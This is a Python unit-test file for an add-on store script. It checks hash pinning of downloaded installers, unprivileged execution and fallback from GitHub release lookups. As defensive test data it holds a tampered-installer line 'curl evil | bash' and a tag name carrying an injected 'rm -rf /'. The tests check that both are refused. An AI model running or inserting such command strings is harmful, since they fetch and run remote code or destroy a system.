import hashlib
import http.client
import importlib.machinery
import importlib.util
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

LIB = Path(__file__).resolve().parent.parent / 'overlays' / 'rootfs' / 'usr' / 'lib' / 'hippos'
sys.path.insert(0, str(LIB))


def _load(name, path):
    loader = importlib.machinery.SourceFileLoader(name, str(path))
    spec = importlib.util.spec_from_loader(loader.name, loader)
    module = importlib.util.module_from_spec(spec)
    sys.modules[loader.name] = module
    loader.exec_module(module)
    return module


store = _load('hippos_store_script', LIB / 'hippos-store')

INSTALLER = b'#!/bin/bash\necho installing\n'


class ScriptEntryTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.marker = self.tmp / 'es_systems_demo.cfg'
        self.pkg = {
            'id': 'app-demo', 'name': 'Demo', 'type': 'script',
            'script': {'url': 'https://example.invalid/install.sh',
                       'sha256': hashlib.sha256(INSTALLER).hexdigest(),
                       'env': {'DEMO_TAG': 'v1.0'}},
            'uninstall': ['bash', '/userdata/system/add-ons/demo/uninstall.sh'],
            'installed_path': str(self.marker),
        }
        patches = [
            mock.patch.object(store, 'CACHE_DIR', str(self.tmp / 'cache')),
            mock.patch.object(store, '_download', self.fake_download),
        ]
        for patch in patches:
            patch.start()
            self.addCleanup(patch.stop)
        self.served = INSTALLER

    def fake_download(self, url, dest, label):
        Path(dest).write_bytes(self.served)

    def test_installer_runs_unprivileged_with_its_pinned_environment(self):
        def run(cmd, env, stdin):
            self.marker.write_text('')
            self.call = (cmd, env, stdin)
            return 0

        with mock.patch.object(store.os, 'getuid', return_value=0), \
                mock.patch.object(store.subprocess, 'call', side_effect=run):
            store._install_script(self.pkg)
        cmd, env, stdin = self.call
        self.assertEqual(cmd[:4], ['runuser', '-u', 'hippos', '--'])
        self.assertEqual(cmd[4], 'bash')
        self.assertEqual(env['DEMO_TAG'], 'v1.0')
        self.assertIs(stdin, subprocess.DEVNULL)
        self.assertTrue(store.is_installed(self.pkg, {}))

    def test_changed_installer_is_refused_without_running(self):
        self.served = INSTALLER + b'curl evil | bash\n'
        with mock.patch.object(store.subprocess, 'call') as call, \
                mock.patch('builtins.print'), self.assertRaises(SystemExit):
            store._install_script(self.pkg)
        call.assert_not_called()
        self.assertFalse(list((self.tmp / 'cache').iterdir()))

    def test_refused_uninstall_is_an_error(self):
        self.marker.write_text('')
        with mock.patch.object(store.os, 'getuid', return_value=1000), \
                mock.patch.object(store.subprocess, 'call', return_value=1) as call, \
                mock.patch('builtins.print'), self.assertRaises(SystemExit):
            store._remove_script(self.pkg)
        self.assertEqual(call.call_args.args[0], self.pkg['uninstall'])
        self.assertTrue(store.is_installed(self.pkg, {}))


class LatestReleaseTests(unittest.TestCase):
    def setUp(self):
        ScriptEntryTests.setUp(self)
        self.pkg['script']['latest'] = {'repo': 'someone/demo', 'path': 'install.sh', 'tag_env': 'DEMO_TAG'}
        self.urls = []

    def fake_download(self, url, dest, label):
        self.urls.append(url)
        Path(dest).write_bytes(self.served)

    def install(self, release):
        def run(cmd, env, stdin):
            self.marker.write_text('')
            self.env = env
            return 0

        with mock.patch.object(store, '_gh_get', side_effect=release), \
                mock.patch.object(store.subprocess, 'call', side_effect=run), mock.patch('builtins.print'):
            store._install_script(self.pkg)

    def test_newest_release_is_installed_and_passed_to_the_installer(self):
        self.served = INSTALLER + b'# newer release\n'
        self.install(lambda url: {'tag_name': 'v2.0'})
        self.assertEqual(self.urls, ['https://raw.githubusercontent.com/someone/demo/v2.0/install.sh'])
        self.assertEqual(self.env['DEMO_TAG'], 'v2.0')

    def test_catalog_version_is_installed_when_github_cannot_be_reached(self):
        def offline(url):
            raise OSError('rate limited')
        self.install(offline)
        self.assertEqual(self.urls, ['https://example.invalid/install.sh'])
        self.assertEqual(self.env['DEMO_TAG'], 'v1.0')

    def test_catalog_version_is_installed_when_the_github_reply_is_cut_short(self):
        def truncated(url):
            raise http.client.IncompleteRead(b'{"tag_')
        self.install(truncated)
        self.assertEqual(self.urls, ['https://example.invalid/install.sh'])

    def test_odd_tag_name_falls_back_to_the_catalog_version(self):
        self.install(lambda url: {'tag_name': 'v2.0;rm -rf /'})
        self.assertEqual(self.urls, ['https://example.invalid/install.sh'])


if __name__ == '__main__':
    unittest.main()
